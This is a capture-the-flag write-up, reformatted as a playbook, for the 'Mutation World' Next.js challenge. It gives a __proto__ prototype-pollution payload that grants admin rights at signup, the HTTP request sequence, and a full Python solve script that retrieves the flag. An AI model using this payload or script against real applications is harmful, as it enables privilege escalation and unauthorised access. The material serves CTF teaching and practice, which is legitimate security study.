# writeups

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AE6ECBF7D58F2831`
> Repository: umair-aziz025/CTF_WRITEUPS
> Original path: Ramadan CTF 2026/writeups/mutation_world_writeup.md
> Source: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/mutation_world_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Ramadan CTF 2026
**Difficulty:** 

## Description

The application is a Next.js site with username-only signup and login flows: POST /api/createUser with JSON {"username": "..."} POST /api/login with JSON {"username": "..."} The dashboard frontend also reveals that a restricted attraction exists and that the backend may return a flag field when generating a ticket: POST /api/generateTicket with JSON {"attractionId": ...}

## Concept

The backend unsafely merges attacker-controlled JSON during user creation. By sending a proto object, we can prototype-pollute the created user so that isAdmin is inherited as true. This payload is enough to create an admin session: After logging in with that username, the dashboard renders with the ADMIN badge and exposes the hidden attraction: Capture The Flag attractionId: 5 restricted: true

## Objective

Reproduce the documented solution for writeups and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Root cause
- Live exploit request sequence
- Flag
- Solve script

## Tools

python, file

## Phases

### analysis: Root cause

The backend unsafely merges attacker-controlled JSON during user creation. By sending a proto object, we can prototype-pollute the created user so that isAdmin is inherited as true. This payload is enough to create an admin session: After logging in with that username, the dashboard renders with the ADMIN badge and exposes the hidden attraction: Capture The Flag attractionId: 5 restricted: true

Documented artifact:
{
  "username": "mutant_demo",
  "__proto__": {
    "isAdmin": true
  }
}

### exploitation: Live exploit request sequence

Observed response:

Documented artifact:
{
  "message": "Ticket Generated",
  "flag": "<REDACTED_FLAG>"
}

**Expected:** POST /api/createUser
Content-Type: application/json

{"username":"mutant_demo","__proto__":{"isAdmin":true}}
...
POST /api/login
Content-Type: application/json

{"username":"mutant_demo"}
...
POST /api/generateTicket
Content-Type: application/json

{"attractionId":5}

### flag_recovery: Flag

Perform the documented Flag step.

**Expected:** <REDACTED_FLAG>

### exploitation: Solve script

Perform the documented Solve script step.

```python
import argparse
import random
import re
import string
import sys

import requests

def random_username(prefix: str = "mutant") -> str:
    suffix = "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(8))
    return f"{prefix}_{suffix}"

def create_admin_session(base_url: str, username: str) -> requests.Session:
    session = requests.Session()

    create_response = session.post(
        f"{base_url}/api/createUser",
        json={"username": username, "__proto__": {"isAdmin": True}},
        timeout=10,
    )
    create_response.raise_for_status()

    login_response = session.post(
        f"{base_url}/api/login",
        json={"username": username},
        timeout=10,
    )
    login_response.raise_for_status()

    return session

def fetch_flag(base_url: str, session: requests.Session) -> str:
    ticket_response = session.post(
        f"{base_url}/api/generateTicket",
        json={"attractionId": 5},
        timeout=10,
    )
    ticket_response.raise_for_status()

    data = ticket_response.json()
    flag = data.get("flag", "")
    if not re.fullmatch(r"VBD\{[^}]+\}", flag):
        raise ValueError(f"Unexpected response: {data}")
    return flag

def main() -> int:
    parser = argparse.ArgumentParser(description="Solve the Mutation World web challenge")
    parser.add_argument(
        "--url",
        default="http://ctf.vulnbydefault.com:36201",
        help="Base URL of the Mutation World instance",
    )
    parser.add_argument(
        "--username",
        default=random_username(),
        help="Username to register for the exploit",
    )
    args = parser.parse_args()

    try:
        session = create_admin_session(args.url.rstrip("/"), args.username)
        flag = fetch_flag(args.url.rstrip("/"), session)
    except Exception as exc:
        print(f"[!] Exploit failed: {exc}", file=sys.stderr)
        return 1

    print(f"[+] Username: {args.username}")
    print(f"[+] Flag: {flag}")
    return 0

if __name__ == "__main__":
    raise SystemExit(main())
```

### analysis: Run

Perform the documented Run step.

```bash
python solve_mutation_world.py
```

## Source

- Repository: `umair-aziz025/CTF_WRITEUPS`
- Path: `Ramadan CTF 2026/writeups/mutation_world_writeup.md`
- Commit: `6146a7dc24011d0b95b3d937eafbe2cd343c24d8`
- URL: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/Ramadan%20CTF%202026/writeups/mutation_world_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
